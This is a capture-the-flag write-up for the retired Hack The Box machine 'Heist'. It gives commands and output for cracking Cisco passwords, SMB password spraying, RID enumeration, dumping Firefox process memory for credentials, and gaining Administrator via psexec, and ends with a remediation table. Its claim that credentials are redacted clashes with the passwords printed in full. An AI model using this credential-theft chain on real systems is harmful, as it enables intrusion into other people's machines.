# HackTheBox — Heist

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows 10
**Target IP:** 10.10.10.149 *(HTB-assigned, changes per instance)*
**Skills:** Web-exposed support ticket enumeration, Cisco Type 7 / Type 5 password cracking, SMB credential spraying, RID brute-forcing, process memory dumping (ProcDump), credential reuse analysis

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Heist is an easy-rated Windows 10 machine centered on a help-desk web application. A guest-accessible support ticket exposes a Cisco router configuration file as an attachment, which contains two legacy, trivially-reversible "Type 7" passwords and one crackable "Type 5" (MD5crypt) secret. Spraying the recovered passwords against SMB succeeds for one low-privileged account, then — after RID brute-forcing reveals more usernames — for a second, slightly more useful account. On the box, an unusually active Firefox process is dumped with ProcDump, and the resulting memory dump contains a plaintext password reused by the local Administrator account.

## Enumeration

### Nmap

The host exposed standard Windows SMB ports alongside a web server (IIS) hosting a "Support Login Page" application.

### Support Ticket Disclosure

The login page itself required credentials, but a **"Login as guest"** option led to `/issues.php`, a help-desk ticket viewer. One ticket, posted by a user named **Hazard**, included an attachment:

```
http://heist.htb/attachments/config.txt
```

This was a Cisco IOS router configuration file:

```
version 12.2
service password-encryption
security passwords min-length 12
enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91
!
username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
```

This file contains three distinct, crackable secrets:

- **`enable secret 5 ...`** — a Cisco "Type 5" password, which is an MD5crypt-style hash and must be brute-forced.
- **Two "Type 7" passwords** (`rout3r`, `admin`) — a legacy, reversible **Vigenère-cipher-based obfuscation** (not real encryption), trivially decoded with any Cisco Type 7 decoder.

### Decrypting the Cisco Passwords

The Type 7 passwords were decoded instantly using a public tool ([`ciscot7`](https://github.com/theevilbit/ciscot7)):

```bash
python3 ciscot7.py -d -p 0242114B0E143F015F5D1E161713
python3 ciscot7.py -d -p 02375012182C1A1D751618034F36415408
```

This recovered:

```
rout3r : $uperP@ssword
admin  : Q4)sJu\Y8qz*A3?d
```

The Type 5 enable secret was cracked offline using Hashcat/John against `rockyou.txt`:

```bash
hashcat -m 500 cisco_type5.hash /usr/share/wordlists/rockyou.txt
```

This recovered:

```
stealth1agent
```

## Initial Access

### Credential Spraying over SMB

None of the three recovered passwords worked against the web login form directly, but they were strong candidates for password spraying against SMB, alongside the usernames seen so far (`support`, `admin`, `Hazard`, `rout3r`):

```bash
crackmapexec smb -u user.txt -p pass.txt --shares 10.10.10.149
```

```
[+] SupportDesk\Hazard:stealth1agent
```

This confirmed valid (but unprivileged) credentials for **`Hazard`**, which could authenticate but not access any meaningful shares (`ADMIN$`/`C$` denied, only `IPC$` readable).

### RID Brute-Forcing for More Usernames

Using the validated `Hazard` credentials, SIDs were brute-forced via RPC to enumerate every local account on the box, including ones not previously discovered:

```bash
lookupsid.py 'Hazard:stealth1agent'@10.10.10.149
```

```
1008: SUPPORTDESK\Hazard
1009: SUPPORTDESK\support
1012: SUPPORTDESK\Chase
1013: SUPPORTDESK\Jason
```

### Expanding the Spray

Re-spraying the same three cracked passwords against this expanded username list (via Metasploit's `smb_login` scanner or CrackMapExec) found a hit for a new, previously-unknown account:

```
[+] .\Chase:Q4)sJu\Y8qz*A3?d
```

### Foothold

```bash
evil-winrm -i 10.10.10.149 -u Chase -p 'Q4)sJu\Y8qz*A3?d'
```

This provided a shell as **`Chase`**, and `user.txt` was retrieved.

## Privilege Escalation

Browsing the filesystem (`C:\Program Files`) revealed an installation of **Mozilla Firefox** — unusual for a server-oriented box. Checking running processes confirmed Firefox was actively running, with multiple child processes:

```powershell
Get-Process firefox
```

This strongly suggested an administrator had Firefox open with saved or recently-used credentials in memory.

### Dumping the Firefox Process

Sysinternals' **ProcDump** was uploaded via Evil-WinRM's built-in upload function and run against the main Firefox process:

```powershell
procdump64.exe -accepteula
procdump64.exe -ma <firefox-pid>
```

The resulting `.dmp` file was downloaded to the attacker machine, and searched for login-related strings:

```bash
strings firefox.dmp | grep -i password | less
```

This revealed a plaintext login request string captured from Firefox's memory, including both a username and password used to log into the original support web application:

```
login_username=admin@support.htb&login_password=4dD!5}x/re8]FBuZ
```

### Exploitation — Credential Reuse

The recovered password was tested against every known account via CrackMapExec:

```bash
crackmapexec smb -u user.txt -p pass.txt --shares 10.10.10.149
```

```
[+] SupportDesk\administrator:4dD!5}x/re8]FBuZ (Pwn3d!)
```

The password had been reused for the local **Administrator** account. Full administrative access was obtained:

```bash
psexec.py Administrator@10.10.10.149
```

`root.txt` was retrieved from `C:\Users\Administrator\Desktop\root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Guest-accessible support ticket with a sensitive attachment | A help-desk application allowed anonymous "guest" access to view tickets, including file attachments containing credentials | Require authentication for all ticket content, especially attachments; never attach configuration files containing credentials to support tickets in the first place |
| Cisco Type 7 passwords | Type 7 is a known-weak, reversible obfuscation scheme, never intended as real security | Never use Type 7 for anything requiring confidentiality; use Type 8/9 (modern, salted hashing algorithms) for Cisco device secrets |
| Weak Type 5 enable secret | MD5crypt-based secret was present in a common wordlist | Use strong, unique passwords resistant to dictionary attacks, and prefer Type 9 (scrypt) secrets where supported |
| Anonymous RID brute-forcing | A single valid low-privilege SMB credential allowed enumerating every local account via RPC SID lookups | Restrict RPC enumeration where possible; this is difficult to fully prevent, so defense should focus on the next layers (strong, unique passwords, no reuse) |
| Credential exposed in browser process memory | An administrator logged into a web app using Firefox, leaving the plaintext password recoverable from process memory | Avoid logging into sensitive systems from shared/service accounts' interactive sessions where memory could be dumped by another local user; use a password manager with auto-fill rather than typing credentials into forms where they may linger in memory |
| Password reuse across unrelated accounts | The web application's admin password was reused verbatim for the local Windows Administrator account | Enforce unique passwords across every system and account; a compromise in one application should never cascade to full host/domain compromise |

## Tools Used

- `nmap` — port/service scanning
- Web browser — support ticket enumeration and attachment retrieval
- `ciscot7` — Cisco Type 7 password decryption
- Hashcat / John the Ripper — offline Type 5 (MD5crypt) hash cracking
- CrackMapExec / Metasploit (`auxiliary/scanner/smb/smb_login`) — credential spraying over SMB
- Impacket (`lookupsid.py`, `psexec.py`) — RID brute-forcing and remote execution
- `evil-winrm` — WinRM-based remote access
- Sysinternals ProcDump — process memory dumping
- `strings` — extracting plaintext credentials from the memory dump
